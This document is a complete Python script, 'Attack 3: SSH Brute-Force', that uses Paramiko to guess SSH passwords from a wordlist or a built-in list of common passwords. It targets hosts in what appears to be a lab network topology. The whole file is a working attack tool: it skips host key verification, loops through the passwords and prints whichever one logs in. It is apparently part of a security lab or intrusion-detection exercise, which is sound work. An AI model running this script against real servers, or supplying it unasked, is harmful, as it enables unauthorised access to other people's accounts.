#!/usr/bin/env python3
"""
Attack 3: SSH Brute-Force
==========================
Iterates over a password wordlist trying to authenticate via SSH.
Implemented with Paramiko — no Hydra or other external attack tools.

Topology context:
  Attacker : internet (10.2.0.2)  OR  ws2/ws3 (10.1.0.x)
  Targets  : http (10.12.0.10), ntp (10.12.0.30), ftp (10.12.0.40)
             (all run sshd per topo.py)

Usage:
  sudo python3 attack3_ssh_bruteforce.py --target 10.12.0.10 --user root --wordlist passwords.txt
  sudo python3 attack3_ssh_bruteforce.py --target 10.12.0.40 --user admin   # demo mode (no wordlist)
"""

import argparse, time, sys

try:
    import paramiko
except ImportError:
    sys.exit("pip install paramiko")

DEMO_PASSWORDS = [
    "123456","password","admin","letmein","qwerty","monkey","dragon",
    "master","welcome","login","root","toor","pass","test","1234","secret",
]

def try_login(host, port, user, password, timeout):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        c.connect(host, port=port, username=user, password=password,
                  timeout=timeout, allow_agent=False, look_for_keys=False)
        c.close()
        return True
    except paramiko.AuthenticationException:
        return False
    except Exception:
        return False

def main():
    ap = argparse.ArgumentParser(description="SSH Brute-Force (Paramiko)")
    ap.add_argument("--target",  default="10.12.0.10", help="Target IP (default: http server)")
    ap.add_argument("--user",    default="root",        help="Username (default: root)")
    ap.add_argument("--port",    type=int, default=22,  help="SSH port (default: 22)")
    ap.add_argument("--wordlist",default=None,          help="Password file (one per line)")
    ap.add_argument("--delay",   type=float, default=0.0, help="Delay between attempts (s)")
    ap.add_argument("--timeout", type=float, default=3.0, help="Per-attempt timeout (s)")
    args = ap.parse_args()

    if args.wordlist:
        with open(args.wordlist) as f:
            passwords = [l.strip() for l in f if l.strip()]
    else:
        print("[!] No wordlist — using built-in demo list.")
        passwords = DEMO_PASSWORDS

    print(f"[*] Brute-forcing {args.target}:{args.port} user='{args.user}' ({len(passwords)} passwords)")
    for i, pw in enumerate(passwords, 1):
        print(f"  [{i}/{len(passwords)}] {pw!r:<20}", end="\r", flush=True)
        if try_login(args.target, args.port, args.user, pw, args.timeout):
            print(f"\n[+] SUCCESS — password: {pw!r}")
            return
        if args.delay:
            time.sleep(args.delay)
    print(f"\n[-] Exhausted wordlist — password not found.")

if __name__ == "__main__":
    main()
